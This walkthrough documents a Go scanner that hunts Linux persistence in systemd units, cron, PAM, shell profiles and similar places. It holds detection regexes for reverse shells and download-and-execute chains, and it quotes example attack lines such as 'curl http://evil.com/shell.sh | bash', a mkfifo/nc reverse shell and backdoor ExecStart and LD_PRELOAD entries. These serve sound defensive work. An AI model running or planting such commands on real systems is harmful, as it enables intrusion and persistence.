# Implementation Walkthrough

This document walks through the actual code. We'll cover the pattern engine, scanner module structure, the parallel execution pipeline, baseline diffing, and the ignore-list mechanism.

## File Structure Walkthrough

```
systemd-persistence-scanner/
├── cmd/sentinel/
│   └── main.go              # Entry point, blank import for scanner registration
├── pkg/types/
│   └── types.go             # Severity, Finding, ScanResult
├── internal/
│   ├── cli/
│   │   ├── root.go          # Cobra root command, global flags
│   │   ├── scan.go          # Scan subcommand
│   │   └── baseline.go      # Baseline save/diff subcommands
│   ├── scanner/
│   │   ├── scanner.go       # Scanner interface, registry and RunAll()
│   │   ├── root.go          # File access below --root
│   │   ├── patterns.go      # 18 patterns and MatchLine()
│   │   ├── helpers.go       # Shared line handling
│   │   ├── shell.go         # Reads shell scripts by the command
│   │   ├── systemd.go       # Systemd unit scanner
│   │   ├── envfile.go       # Environment files that units name
│   │   ├── cron.go          # Cron job scanner
│   │   ├── profile.go       # Shell profile scanner
│   │   ├── ssh.go           # SSH config/keys scanner
│   │   ├── sshrc.go         # System-wide sshrc scanner
│   │   ├── preload.go       # LD_PRELOAD scanner
│   │   ├── kernel.go        # Kernel module scanner
│   │   ├── udev.go          # Udev rules scanner
│   │   ├── initd.go         # Init.d/rc.local scanner
│   │   ├── xdg.go           # XDG autostart scanner
│   │   ├── atjob.go         # At job scanner
│   │   ├── motd.go          # MOTD scripts scanner
│   │   ├── pam.go           # PAM config scanner
│   │   ├── pamstack.go      # Follows auth rules the way libpam does
│   │   ├── logrotate.go     # Logrotate hooks scanner
│   │   ├── generator.go     # Systemd generator scanner
│   │   ├── completion.go    # Bash completion scanner
│   │   └── netifhook.go     # Network interface hooks scanner
│   ├── baseline/
│   │   └── baseline.go      # Snapshot save/load/diff
│   ├── config/
│   │   └── config.go        # Ignore-list parsing and filtering
│   ├── report/
│   │   ├── terminal.go      # Color-coded terminal output
│   │   └── json.go          # Structured JSON output
│   └── ui/
│       ├── banner.go        # ASCII SENTINEL banner
│       ├── color.go         # ANSI color functions (fatih/color wrappers)
│       └── spinner.go       # Braille frame spinner animation
└── testdata/                # Per-scanner fixture files, linked into a small system
```

## The Pattern Engine

The pattern engine is the core detection mechanism. Every scanner delegates content analysis to it.

### Compiled Regex Patterns

All patterns are compiled once at package initialization. Each pattern targets a specific class of suspicious behavior:

```go
var ReverseShellPattern = regexp.MustCompile(
    `/dev/(tcp|udp)/` +
        `|` +
        `\bmkfifo\b.*\bnc\b` +
        `|` +
        `\bsocat\b.*\b(?i:exec|system|shell):` +
        `|` +
        `python[23]?\s+-c\s+.*socket` +
        `|` +
        `perl\s+(-\S+\s+)*-e\s+.*(?i:socket)` +
        `|` +
        `ruby\s+-rsocket`,
)
```

This single regex matches six different reverse shell implementations. The `\b` word boundary anchors prevent false positives on strings that happen to contain "nc" as a substring (like "once" or "function").

A pattern has to accept a command in every form the program itself accepts. socat reads its address keywords in any case, hence the `(?i:...)` group, and the usual manual writes them in capitals: `EXEC:/bin/bash`. perl takes other options in front of `-e`, and one of the best known one-liners begins with `perl -MIO -e`. The reverse matters just as much. `| sha256sum` starts with the letters `sh`, so a pattern for `| sh` needs a `\b` behind it, or every checksum of a download is reported as an attack.

The `regexp.MustCompile` call panics if the regex is invalid. This is intentional: a broken pattern is a compile-time bug, not a runtime error. If the pattern compiles, it's guaranteed to work for the lifetime of the program.

### The SuspiciousPatterns Slice

Patterns are collected into an ordered slice with severity labels:

```go
var SuspiciousPatterns = []PatternMatch{
    {ReverseShellPattern, types.SeverityCritical, "reverse shell pattern"},
    {DownloadExecPattern, types.SeverityHigh, "download-and-execute chain"},
    {EncodingPattern, types.SeverityHigh, "encoded/obfuscated payload"},
    {NetworkToolPattern, types.SeverityMedium, "network tool invocation"},
    // ... 14 more patterns
}
```

All patterns are checked, so the order does not affect whether a line matches. It only decides which label the line gets when two patterns of the same severity match: the first one in the slice.

### MatchLine: The Core API

Every scanner calls this function to analyze a line of text:

```go
func MatchLine(
    line string,
) (matched bool, sev types.Severity, label string) {
    best := types.SeverityInfo
    for _, p := range SuspiciousPatterns {
        if p.Pattern.MatchString(line) {
            if !matched || p.Severity > best {
                best = p.Severity
                label = p.Label
            }
            matched = true
        }
    }
    return matched, best, label
}
```

The key design decision: when a line matches multiple patterns, only the highest severity is returned. Consider this line:

```
curl http://evil.com/shell.sh | bash
```

This matches NetworkToolPattern (medium: "network tool invocation") and DownloadExecPattern (high: "download-and-execute chain"). MatchLine returns "high" with the label "download-and-execute chain" because that's the more specific and dangerous classification.

Without this deduplication, a single malicious line would generate multiple findings at different severities, creating noise and confusion in the report.

### When a Regex Is Not Enough

`alias ls='/home/alice/.x'` is a hijack, and `alias ls='ls --color=auto'` is in every stock `.bashrc` on Debian. The difference is whether the same name stands on both sides. A regular expression with a backreference could say that, but Go's have none. So this row of the table is a function:

```go
type LineMatcher interface {
    MatchString(line string) bool
}

type matchFunc func(line string) bool

func (match matchFunc) MatchString(line string) bool {
    return match(line)
}

var AliasHijackPattern = matchFunc(hijacksAlias)
```

`*regexp.Regexp` already has a `MatchString` method with this signature, so the other rows fit the interface without a change. That is the use of small interfaces in Go: they describe what the caller needs, and existing types satisfy them without knowing about it.

`hijacksAlias()` first has to find the definitions, and quotes make that harder than it sounds:

```bash
: "alias for you"; alias sudo=/home/alice/.x
```

The first `alias` is only text. A search that starts reading there takes the quote behind `you` for an opening one and swallows the real definition. So the function splits the line into words from its beginning, where the shell starts to pair quotes as well. It takes the quotes off each word, because `alias 'sudo'=...` defines the same alias. Quoted text is not ignored, though. `eval "alias sudo=/home/alice/.x"` and `PROMPT_COMMAND='alias sudo=/home/alice/.x'` both run it, so a quoted word is read once more as a line of its own.

`redefinesCommand()` then compares the two names:

```go
program, arguments, _ := strings.Cut(
    strings.TrimPrefix(strings.TrimSpace(value), "command "), " ",
)
return strings.TrimPrefix(program, `\`) != name ||
    (startsPrograms && arguments != "") ||
    shellOperators.MatchString(arguments)
```

An exemption in a security tool is a place to hide, so each condition closes one. `alias ls='ls; /home/alice/.x'` runs the right command first, and the shell operator gives it away. `alias sudo='sudo /home/alice/.x'` has no operator at all, but `sudo`, `su` and `ssh` start what their arguments name, so for those three any argument counts. One `alias` command can hold several definitions, and each of them is checked.

## Scanner Module Structure

Every scanner follows the same structure. Let's walk through the systemd scanner as the most complex example.

### Registration and Interface

```go
func init() {
    Register(&SystemdScanner{})
}

type SystemdScanner struct{}

func (s *SystemdScanner) Name() string {
    return systemdScannerName
}
```

The empty struct carries no state. Scanners are stateless: they receive the root to scan, read files through it, and return findings. No caching, no configuration, no side effects beyond filesystem reads.

### Directory Enumeration

```go
func (s *SystemdScanner) Scan(root *Root) []types.Finding {
    homes := root.FindUserDirs()
    dirs := slices.Clone(systemdDirs)
    for _, home := range homes {
        for _, dir := range systemdHomeDirs {
            dirs = append(dirs, filepath.Join(home, dir))
        }
    }

    env := &environmentSearch{
        root: root, homes: homes, read: map[string]bool{},
    }
    var findings []types.Finding
    for _, dir := range root.Distinct(dirs) {
        findings = append(findings, s.scanDir(root, dir, env)...)
    }
    return findings
}
```

The two lists hold the directories that systemd loads units from: for the system, for the user managers, and inside each home directory. They are not guesswork. `systemd-analyze unit-paths --system` prints the first part on a running machine, and `--user` prints the rest. Only the directories that systemd fills itself, with generated and transient units, are missing here.

`Distinct()` drops a path that leads to the same place as an earlier one. Older distributions keep their units in /lib/systemd/system, so it has to be on the list. On current ones /lib is a link to /usr/lib, and without this step every finding would show up twice. The report then uses the name that comes first in the list, so the order matters: systemd installs /etc/xdg/systemd/user as a link to /etc/systemd/user, and an ignore rule will name the second. The generator, udev and kernel scanners use `Distinct()` as well. For the kernel scanner it matters for single files too, because Debian ships /etc/modules-load.d/modules.conf as a link to /etc/modules.

All of these are paths as the target sees them. Root finds the matching files below `--root`, which is what makes it possible to scan mounted filesystems or test fixtures with the same code.

### Unit File Analysis

The scanDir method filters files by extension (.service, .timer, .socket, .path) and maps each extension to its MITRE technique:

```go
mitre := mitreSystemd
switch ext {
case ".timer":
    mitre = mitreTimer
case ".path":
    mitre = mitrePath
}
```

Timers get T1053.006 (Systemd Timers), path units get T1543.002 (Systemd Service), and services/sockets get the default T1543.002. This granularity matters for ATT&CK coverage mapping.

The analyzeUnit method looks at the directives that run something, set an environment variable, or name a path to watch:

```go
var unitDirective = regexp.MustCompile(
    `^\s*((?:Exec|Environment|Path|DirectoryNotEmpty)\w*)\s*=\s*(.*)`,
)

for _, d := range readDirectives(root, path, unitDirective) {
    matched, sev, label := MatchLine(d.value)
    if matched {
        findings = append(findings, types.Finding{
            Severity: sev,
            Title:    "Suspicious " + d.key + ": " + label,
            Evidence: d.line,
        })
    }
    if d.key == environmentFileKey {
        environmentFiles = append(environmentFiles, d.value)
    }
}
findings = append(
    findings, env.scan(path, mitre, environmentFiles)...,
)
```

The pattern matches by the beginning of the name instead of listing names. systemd has about ten directives that start with `Exec`, new ones are added now and then, and a list that misses one is a gap nobody notices. `Path` stands for the four in a .path unit that begin with it, such as `PathExists` and `PathChanged`. The value goes to MatchLine() as it is. Characters that systemd allows in front of the program, such as the `-` for "ignore the exit code", do no harm, because the patterns search anywhere in the text.

An `EnvironmentFile=` line only names a file, and the settings are in there, so that file is searched too. Finding it is a task of its own, described further down.

`readDirectives()` in helpers.go turns the lines of the file into directives the way systemd does. The section on reading a format explains it.

After content analysis, the scanner checks two filesystem properties:

```go
if root.IsWorldWritable(path) {
    findings = append(findings, types.Finding{
        Severity: types.SeverityMedium,
        Title:    "World-writable unit file",
    })
}

if root.ModifiedWithin(path, 24*time.Hour) {
    findings = append(findings, types.Finding{
        Severity: types.SeverityMedium,
        Title:    "Recently modified unit file",
        Evidence: withChecksum(
            root, path, "Modified within the last 24 hours",
        ),
    })
}
```

World-writable means any user can modify the file to inject malicious ExecStart commands. Recently modified (within 24 hours) is a heuristic: legitimate unit files change rarely, but a freshly planted backdoor was just written.

Both checks are false for anything but a regular file. `systemctl mask` replaces a unit with a link to `/dev/null`, and everyone may write to that device, so without this rule every masked unit would be reported as world-writable.

`withChecksum()` appends a checksum of the content to the evidence, for example `Modified within the last 24 hours (sha256 b55a2f157e5764b698cbcaa216dd2c4d)`. That is the first half of what `sha256sum` prints for the file. The section on baseline diffing explains why it is there.

### Drop-in Override Scanning

Systemd supports drop-in directories (service-name.d/*.conf) that override the main unit file. Attackers can add an override that replaces ExecStart without touching the original file:

```go
entries := root.ListDir(dir)
for _, e := range entries {
    if strings.HasSuffix(e.Name(), dropInSuffix) {
        dropinDir := filepath.Join(dir, e.Name())
        for _, f := range root.ListFiles(dropinDir) {
            if strings.HasSuffix(f, ".conf") {
                findings = append(
                    findings,
                    s.analyzeUnit(root, f, mitreSystemd, env)...,
                )
            }
        }
    }
}
```

This catches `sshd.service.d/override.conf` containing `ExecStartPost=/tmp/.backdoor` or `Environment=LD_PRELOAD=/usr/lib/.evil.so`. Only the name of the entry counts. Asking whether it is a directory as well would leave out `sshd.service.d -> /opt/.x`, because a link is not a directory, and systemd follows it all the same.

### Environment Files

`EnvironmentFile=-/etc/default/%p-%i` is an ordinary line for a template unit. The `-` says that the file may be missing. `%p` and `%i` are specifiers, which systemd fills in when it starts the unit: for `app@web.service` they become `app` and `web`. Wildcards are allowed too.

`resolveSpecifiers()` in envfile.go does the same as far as it can. Everything about the unit's name follows from the name of its file. Other values exist only on a running system. The instance of `app@.service` is whatever somebody starts, and `%H` is the name of the host. Those become `*`, and `Root.Glob()` finds every file that fits:

```go
prefix, instance, _ := strings.Cut(stem, "@")
last := prefix[strings.LastIndex(prefix, "-")+1:]
values := map[string]string{
    "%%": "%",
    "%N": stem,
    "%n": stem + "." + kind,
    "%p": prefix,
    "%P": unitEscapes.Replace(prefix),
    "%i": instance,
    "%I": unitEscapes.Replace(instance),
    "%j": last,
    "%J": unitEscapes.Replace(last),
}
```

`%P`, `%I` and `%J` are the same three values without the escaping that systemd uses in unit names, where a dash stands for a slash.

A wildcard can lead to a file that systemd would not read. The other way round, one is only missed when an unknown value holds a slash, which is rare. When a scanner has to guess, reading too much is the side to err on.

A path can also begin with a specifier for a directory, such as `%h` for the home directory or `%E` for the place of the configuration. The table `specifierDirs` has the value for the system and the one for each user, where `~` stands for all homes that `FindUserDirs()` knows. A few specifiers are in neither list. A unit that uses one of those in front of the path ends up on the list of what was not read in full.

Two limits keep this under control. Several units often share a file, so `environmentSearch` remembers what it has read. And it follows at most a hundred of these lines per unit, because everybody can put a unit with thousands of them into their own home, each with a wildcard, and a scan as root would have to follow them all.

## Reading the Target

The root.go file gives all scanners the same safe way to read the target. `OpenRoot()` fails if the directory cannot be listed, so a typo in `--root` is an error and not an empty report. Everything else is a method on the `*Root` it returns.

### Reading a File

```go
func (r *Root) ReadLines(path string) []string {
    var data strings.Builder
    if !r.read(path, maxFileSize, &data) {
        return nil
    }
    return strings.Split(data.String(), "\n")
}

func (r *Root) read(path string, limit int64, to io.Writer) bool {
    f, size, err := r.open(path)
    if err != nil {
        return false
    }
    defer f.Close()

    _, err = io.Copy(to, io.LimitReader(f, min(size, limit)))
    if err == nil && size > limit {
        err = errTooLarge(limit)
    }
    r.skip(path, err)
    return true
}
```

`read()` writes to anything that takes bytes. `ReadLines()` gives it a buffer, `Checksum()` a SHA-256 hash. The hash keeps no content, so it can have a higher limit without using more memory.

Returning nil instead of an error is intentional. Scanners enumerate many directories, most of which may not exist on a given system. The cron scanner checks /var/spool/cron/crontabs/ which doesn't exist on systems that never used crontab. Returning nil lets the caller move on to the next file.

Missing and unreadable are two different things, though. `skip()` ignores "does not exist" and remembers every other error under the path it belongs to, and the report lists those paths. Otherwise a scan by an ordinary user would look like a clean system, because root's crontab and home directory are exactly the places that user cannot open.

`bufio.Scanner` is the more common way to read lines in Go, and it has a trap: it gives up on a line longer than 64 KB, and the loop ends as if the file were finished. The error is there, but only if you ask for it with `Err()`. A 70 KB comment at the top of a crontab would hide every entry below it. Reading the file first and splitting it afterwards has no limit on the length of a line, and `maxFileSize` keeps the memory bounded.

### Opening Only Regular Files

```go
func openRegular(path string) (*os.File, int64, error) {
    f, err := os.OpenFile(
        path,
        os.O_RDONLY|syscall.O_NONBLOCK|syscall.O_NOFOLLOW, 0,
    )
    if err != nil {
        return nil, 0, err
    }

    info, err := f.Stat()
    if err == nil && !info.Mode().IsRegular() {
        err = errNotRegular
    }
    if err != nil {
        return nil, 0, errors.Join(err, f.Close())
    }
    return f, info.Size(), nil
}
```

`open()` has already looked at the file and refused anything that is not regular. This function checks again, because the files belong to other people and one of them can swap a file between the look and the open. `O_NOFOLLOW` refuses a link that appeared in the meantime, `O_NONBLOCK` keeps a named pipe from blocking, and the second `Stat()` looks at the file that is really open.

### Resolving Links

`resolve()` walks a path one component at a time and is the reason a mounted image can be scanned safely:

```go
target, err := os.Readlink(r.hostPath(next))
if errors.Is(err, syscall.EINVAL) {
    resolved = next
    continue
}
if err != nil {
    return resolved, err
}
```

`readlink` answers `EINVAL` for anything that is not a link, so the common case needs one system call per component. When there is a link, its target is put in front of the components that are still pending, and an absolute target starts again at the top of the root. On an error the function returns the directory it had reached. If `/root` is closed to you, the report then names `/root` once, and not each of the twenty or so files a scan looks for in it.

### ScanFileForPatterns Helper

Many scanners do the same thing: read a shell script, skip comments, call MatchLine, collect findings. This is extracted into a shared helper in helpers.go:

```go
func ScanFileForPatterns(
    root *Root, path, scannerName, mitre string,
) []types.Finding {
    return matchLines(
        root.ReadLines(path), path, scannerName, mitre,
    )
}

func matchLines(
    lines []string, path, scannerName, mitre string,
) []types.Finding {
    var findings []types.Finding
    for _, match := range matchShell(lines, MatchLine) {
        findings = append(findings, types.Finding{
            Scanner:  scannerName,
            Severity: match.severity,
            Title:    match.label,
            Path:     path,
            Evidence: strings.TrimSpace(match.text),
            MITRE:    mitre,
        })
    }
    return findings
}
```

Scanners like profile.go, sshrc.go, and completion.go use this directly, and cron.go uses it for the scripts in cron.daily and its siblings. Scanners with custom parsing (systemd, crontabs, udev) use MatchLine() directly because they need to extract commands from structured formats before matching.

### Reading a Shell Script

`matchShell()` in shell.go works on commands instead of lines, because a shell does. A backslash at the end of a line disappears together with the line end, so `cu\` followed by `rl` is `curl`. A pipe at the end of a line makes the shell wait for the next command. Blank lines and comments may stand in between, and the first comment may follow the pipe on the same line.

There is one catch. A comment ends with its line even when its last character is a backslash:

```bash
true # nothing to see here\
nc -l 4444
```

A shell runs `nc` here. A scanner that joins the two lines sees `herenc -l 4444`, and no pattern matches that. Whether a `#` starts a comment or stands inside quotes is not always clear without a real shell. So `matchShell()` does not try to decide it. It judges each line by itself and then the whole command:

```go
for _, line := range command.lines {
    if matched, sev, label := judge(line); matched {
        found = append(found, shellMatch{
            text: line, severity: sev, label: label,
        })
        worst = max(worst, sev)
    }
}

matched, sev, label := judge(command.whole)
if matched && sev > worst {
    found = []shellMatch{{
        text: command.whole, severity: sev, label: label,
    }}
}
```

The whole command replaces its lines only when it is worse than each of them. In all other cases the lines stay separate findings. That matters for the baseline: a second suspicious line added to a command that already has one is a finding of its own.

`judge` is a function that the caller passes in. ScanFileForPatterns passes MatchLine. The logrotate scanner passes a method that also accepts any command that starts a shell, and preload.go one that only knows the variables of the dynamic linker.

What sentinel does not follow is a quoted string that runs over several lines, such as a Python program behind `python3 -c '`. Its first line is reported as an inline script, and the lines of the program are judged one by one.

It does not connect separate commands either. `mkfifo /run/f; nc 10.0.0.1 4444 < /run/f | sh > /run/f` on one line is a reverse shell pattern. With `mkfifo` on a line of its own, only the second command is reported, as a network tool.

### Reading a Format the Way Its Owner Does

A scanner that splits a file differently from the program that uses it can be fooled. The cron scanner is a good example, because the command starts at a different field in each kind of file:

```go
const (
    nicknameFields      = 1
    anacrontabFields    = 3
    userCrontabFields   = 5
    systemCrontabFields = 6
)
```

`Scan()` knows which file it is looking at and passes the matching number on. `extractCronCommand()` drops that many fields and returns the rest. An environment setting has no command, so the function returns an empty string for it, and the caller matches the whole line.

The same thought is behind `pamRules()` in pamstack.go, `readDirectives()` in helpers.go, `udevRules()` in udev.go, `modprobeLines()` in kernel.go and `shellCommands()` in shell.go. All of these formats continue a line with a backslash, but each has rules of its own:

| Format | Backslash at the end of a line | Comment line inside a continued line |
|--------|--------------------------------|--------------------------------------|
| Shell script | disappears, so a word can be split over two lines | ends the command |
| Unit file | becomes a space | left out |
| Environment file of a unit | disappears | belongs to the value |
| /etc/environment | disappears, in newer versions of pam_env together with the blanks in front of the next line | depends on the pam_env version |
| udev rule | disappears, so a key can be split over two lines | left out |
| PAM | becomes a space | depends on the libpam version |
| modprobe.d | disappears, and so does one in front of any other character: `i\nstall` is `install` | joined like any other line |
| anacrontab | becomes a space | joined like any other line |

A crontab is not in the table. cron has no way to continue a line, so a backslash at the end of one is just the last character of the command.

The end of a line is not the same everywhere either. systemd and udev also end one at a carriage return and at a null byte. `# note`, a carriage return and `RUN+="/tmp/.x"` pass for one long comment at first sight, but udev reads a comment and a rule. `systemdLines()` in helpers.go splits those files the same way, the module lists in modules-load.d included.

Two programs can even read the same file differently. systemd joins lines in a .desktop file, while other desktops do not. A line `Comment=x \` followed by `Exec=/opt/.x` is one long comment to systemd and starts a program everywhere else. `joinEntries()` is on the safe side in such cases: a line that begins a new entry is always read as one, and only the other lines count as a continuation.

When you write a scanner for a new format, look for the code that reads the file, not just for the manual page. The program often comes with a way to check your understanding: `systemd-analyze verify`, `udevadm verify` and `sshd -G -f` read a file you give them and change nothing.

### Following a PAM Stack

A rule in a PAM stack has a module and a control field. The control field says what each answer of the module leads to. `sufficient` is short for `[success=done default=ignore]`: success grants the login at once, unless an earlier rule has refused it, and anything else is ignored. A number skips that many rules.

`authStack()` in pamstack.go collects the auth rules of a service and puts the rules of included files where the include stands. `openingRules()` then looks for a way from the first rule to a granted login, for a user without valid credentials. `letsIn()` answers that for one point, which is the next rule and the verdict so far:

```go
func (w *pamWalk) letsIn(at pamPoint) bool {
    if at.next == len(w.stack) {
        return at.verdict == pamGranted
    }
    if answer, seen := w.known[at]; seen {
        return answer
    }

    answer := false
    for _, result := range w.stack[at.next].results() {
        if w.letsIn(w.after(at, result)) {
            answer = true
            w.wayIn[at.next] = true
        }
    }
    w.known[at] = answer
    return answer
}
```

`results()` lists the answers a module can give to this user. A password check has only one, failure, and pam_permit.so has only success. `pam_succeed_if.so` asks who is logging in, so every answer is possible and each one is followed. `pam_env.so` has no opinion, and its only answer is to be ignored. `after()` looks up what the control field makes of the answer and returns the next point: the following rule, one further down, or the end.

The modules that check no password are written out in two lists. Every other module counts as a password check. That keeps false alarms away, and it makes a missing entry costly: one `required` line with a module that is on neither list, and the scanner takes the whole stack for closed. So `TestPAMScanner_ModulesThatCheckNoCredentials` names every module once more and tries each in two small stacks.

The `known` map keeps this fast. Two ways that meet at the same point have the same future, so each point needs one answer. Without the map, twenty conditions in a row would mean billions of ways through the stack.

`wayIn` marks the rules that lie on a successful way, and the pam_permit.so lines among them are the finding. If you change this code, compare it with the real libpam. A few hundred random stacks run through both will show a misread rule quickly.

## The Parallel Execution Pipeline

### How RunAll Works

```go
func RunAll(root *Root) []types.Finding {
    var (
        mu  sync.Mutex
        all []types.Finding
        g   errgroup.Group
    )

    if !root.FileExists("/etc") {
        root.skip("/etc", errNoEtc)
    }

    for _, s := range registry {
        g.Go(func() error {
            results := s.Scan(root)
            mu.Lock()
            all = append(all, results...)
            mu.Unlock()
            return nil
        })
    }

    _ = g.Wait()
    slices.SortFunc(all, compareFindings)
    return all
}
```

The check for `/etc` catches a root that exists but holds no Linux system, such as a mount point with nothing mounted on it. No scanner would find anything there, and the report should not read like good news.

The loop variable `s` is captured by the closure correctly in Go 1.22+ (loop variable scoping change). Each goroutine gets its own copy of the scanner. They all share one Root, whose list of skipped locations is protected by a mutex of its own.

The mutex protects append to the shared slice. This is the simplest correct approach. An alternative would be channels, but a mutex with append is clearer and slightly faster for this use case (17 goroutines with small bursts of findings).

errgroup.Wait() blocks until all goroutines return. Since our goroutines always return nil, error handling is a no-op. We use errgroup instead of sync.WaitGroup because errgroup provides the same Wait() semantics with a cleaner API, and if we ever need to propagate scanner errors, the infrastructure is already in place.

### A Stable Order

The goroutines finish in a different order on every run, and so do the blocks of findings they append. The last step puts them in order:

```go
func compareFindings(a, b types.Finding) int {
    return cmp.Or(
        cmp.Compare(b.Severity, a.Severity),
        cmp.Compare(a.Scanner, b.Scanner),
        cmp.Compare(a.Path, b.Path),
        cmp.Compare(a.Title, b.Title),
        cmp.Compare(a.Evidence, b.Evidence),
        cmp.Compare(a.MITRE, b.MITRE),
    )
}
```

`cmp.Or` returns its first argument that is not zero, so each line decides only between findings that are equal in all lines above it. In the first one `b` comes before `a`, which puts the highest severity on top.

The comparison covers every field for a reason. `slices.SortFunc` may arrange elements that compare as equal in any order. If two findings could differ and still compare as equal, two scans of the same system could list them in a different order. `TestCompareFindings_LooksAtEveryField` checks the comparison, and `TestRunAll_SameTreeGivesTheSameReport` the result.

## Baseline Diffing

### The Composite Key

The diff algorithm uses a composite key to match findings across scans:

```go
type findingKey struct {
    scanner  string
    path     string
    title    string
    evidence string
}
```

This key identifies a unique finding. A struct of strings is comparable in Go, so it can be a map key as it is. Joining the fields into one string would need a delimiter that never occurs in them, and evidence is a line from somebody else's file: it can contain anything.

Evidence is in the key because one file can hold many findings with the same title. Without it, the second `curl` job in a crontab, the second module in /etc/modules or a new `auth sufficient pam_permit.so` line above an existing one would all count as known.

That only works if the evidence really identifies what was found. Most findings quote the line that matched. A finding about a whole file has no such line, and a fixed text like "rc.local runs as root at boot" would be the same before and after an attacker edits the file. `withChecksum()` in helpers.go adds a checksum of the content to those, so the edited file has different evidence. The modification time would be cheaper to get, but whoever can edit a file can also set its time back.

Evidence and paths can hold any bytes, and that leads to a trap. JSON can only store valid UTF-8. A comment in Latin-1 comes back from the baseline file with a replacement character where the umlaut was, and compared with the line on disk it would look new in every diff. So `keyOf()` puts both sides into the form that JSON can store:

```go
func asStored(text string) string {
    return string([]rune(text))
}
```

A conversion to runes replaces each invalid byte with U+FFFD, and `encoding/json` does exactly the same.

The path is the one the scanned system uses, `/etc/cron.d/job` and not `/mnt/target/etc/cron.d/job`. That is why a baseline of a disk image still fits when the image is mounted somewhere else.

Severity is excluded from the key intentionally. If a world-writable unit file gets its permissions fixed, the finding disappears entirely (good). If the finding's severity changes due to a pattern engine update, it doesn't show up as "new" (also good).

### The Diff Algorithm

```go
func Diff(baseline Snapshot, current []types.Finding) []types.Finding {
    known := make(map[findingKey]bool, len(baseline.Findings))
    for _, f := range baseline.Findings {
        known[keyOf(f)] = true
    }

    var newFindings []types.Finding
    for _, f := range current {
        if !known[keyOf(f)] {
            newFindings = append(newFindings, f)
        }
    }
    return newFindings
}
```

Build a set of known finding keys from the baseline. For each current finding, check if its key exists in the set. If not, it's new. O(n+m) time, O(n) space where n is baseline size and m is current scan size.

## Ignore-List Filtering

### Parser Design

The ignore file uses a simplified YAML-like format:

```yaml
ignore:
  - path: /etc/cron.d/certbot
    scanner: cron
  - title: Kernel module loaded at boot
```

The parser is a hand-written line-by-line state machine. It tracks whether we're inside the `ignore:` block, starts an IgnoreRule at every `- `, and adds each field to the rule it belongs to. Without the lines that skip blanks and comments, the loop is:

```go
for i, rawLine := range strings.Split(string(data), "\n") {
    line := strings.TrimSpace(rawLine)

    if stripComment(line) == "ignore:" {
        inIgnore = true
        continue
    }

    field, startsRule := strings.CutPrefix(line, "- ")
    if startsRule {
        list.Rules = append(list.Rules, IgnoreRule{})
    }
    atMargin := strings.TrimLeft(rawLine, " \t") == rawLine
    if !inIgnore || len(list.Rules) == 0 ||
        (atMargin && !startsRule) {
        return IgnoreList{}, fmt.Errorf(
            "line %d: expected a rule under \"ignore:\"", i+1,
        )
    }

    rule := &list.Rules[len(list.Rules)-1]
    if err := rule.set(field); err != nil {
        return IgnoreList{}, fmt.Errorf("line %d: %w", i+1, err)
    }
}
```

A line it cannot use is an error, never something to skip. The reason is in the next section: a missing field is a wildcard. Suppose you write `paths:` instead of `path:` in a rule for one cron file. If the parser dropped that line, `scanner: cron` would be all that is left of the rule, and every cron finding on the system would disappear without a word. Instead the scan stops:

```
Error: parsing ignore file ignore.yml: line 3: unknown key "paths", expected path, scanner or title
```

Values can be plain, in single quotes or in double quotes, and a `#` after a space starts a comment. Plain values may contain a colon, as in `title: Suspicious cron entry: download-and-execute chain`. Strict YAML wants quotes around that title.

A full YAML parser would be overkill for three fields. The hand-written parser has zero dependencies and handles the exact format the tool documents.

### Matching Logic

The filter applies AND logic within a rule and OR logic across rules:

```go
func (r IgnoreRule) matchesFinding(f types.Finding) bool {
    if r.Path != "" && f.Path != r.Path {
        return false
    }
    if r.Scanner != "" && f.Scanner != r.Scanner {
        return false
    }
    if r.Title != "" && f.Title != r.Title {
        return false
    }
    return true
}
```

Empty fields are wildcards. A rule with only `scanner: cron` suppresses all cron findings. A rule with `path: /etc/cron.d/certbot` and `scanner: cron` suppresses only cron findings for that specific file. This lets users write precise suppression rules without over-suppressing. With `--root /mnt/target` the same rule applies to the certbot file inside the image, so one ignore file serves a machine and copies of its disk.

## Terminal Output

### Severity-Colored Output

RunAll() has already put the critical findings first. The terminal renderer keeps that order and applies per-severity colors:

```go
var severityColor = map[types.Severity]func(a ...any) string{
    types.SeverityCritical: ui.HiRedBold,
    types.SeverityHigh:     ui.RedBold,
    types.SeverityMedium:   ui.YellowBold,
    types.SeverityLow:      ui.CyanBold,
    types.SeverityInfo:     ui.Dim,
}
```

Critical findings appear in bright bold red. Info findings appear dimmed. The visual hierarchy makes it possible to scan output and immediately spot the most dangerous findings.

### Untrusted Text

Paths and evidence come from the machine under investigation, and a terminal does not only show text, it also obeys it. The bytes `ESC [3A` move the cursor up three rows and `ESC [J` clears everything below. An attacker who puts them behind `curl http://... | bash` in a `.bashrc` has the report erase its own finding:

```go
func printable(s string) string {
    var b strings.Builder
    for _, r := range s {
        if r == '\t' || unicode.IsPrint(r) {
            b.WriteRune(r)
            continue
        }
        b.WriteString(strings.Trim(strconv.QuoteRune(r), "'"))
    }
    return b.String()
}
```

Anything that is not a printable character is written as a visible escape, so the operator sees `\x1b[3A\x1b[J` in the evidence line. That is a finding in itself. Only the terminal report does this. The finding, the baseline and the ignore rules keep working with the raw text.

JSON gets the same protection in a different way. `encoding/json` already escapes most control characters, and `PrintJSON()` escapes the rest (DEL and the C1 range), which changes nothing for a program that parses the output.

### The Spinner

The spinner runs on its own goroutine while scanners work:

```go
func (s *Spinner) run() {
    defer s.wg.Done()

    ticker := time.NewTicker(80 * time.Millisecond)
    defer ticker.Stop()

    idx := 0
    for {
        select {
        case <-s.done:
            clearLine()
            return
        case <-ticker.C:
            frame := frames[idx%len(frames)]
            fmt.Printf("\r  %s %s", CyanBold(frame), Magenta(s.msg))
            idx++
        }
    }
}
```

The braille frames (`⠋ ⠙ ⠹ ⠸ ⠼ ⠴ ⠦ ⠧ ⠇ ⠏`) create a smooth rotation at 80ms per frame, and `\r` moves back to the start of the line before each one. The WaitGroup ensures Stop() blocks until the goroutine has cleared the line.

Two decisions are easy to overlook. `Start()` returns at once when `color.NoColor` is set, which the color package does when stdout is not a terminal. `sentinel scan > report.txt` then writes a report and no leftovers of an animation. And the spinner leaves the cursor visible, although many hide it. A hidden cursor stays hidden until something shows it again, and Ctrl-C ends the program before it gets to that. The user would be left with a shell prompt and no cursor. A signal handler could prevent it, but that is a lot of machinery for an animation that usually lasts a fraction of a second.

## Testing Strategy

### Testdata Fixtures

Each scanner has test fixtures in the testdata/ directory. The fixtures are real-format files with known content:

```
testdata/
├── systemd/          # .service, .timer, .path files
├── cron/             # Crontab entries
├── profiles/         # Debian's stock .bashrc and an injected one
├── ssh/              # authorized_keys and sshd_config variants
├── sshrc/            # Clean and malicious sshrc
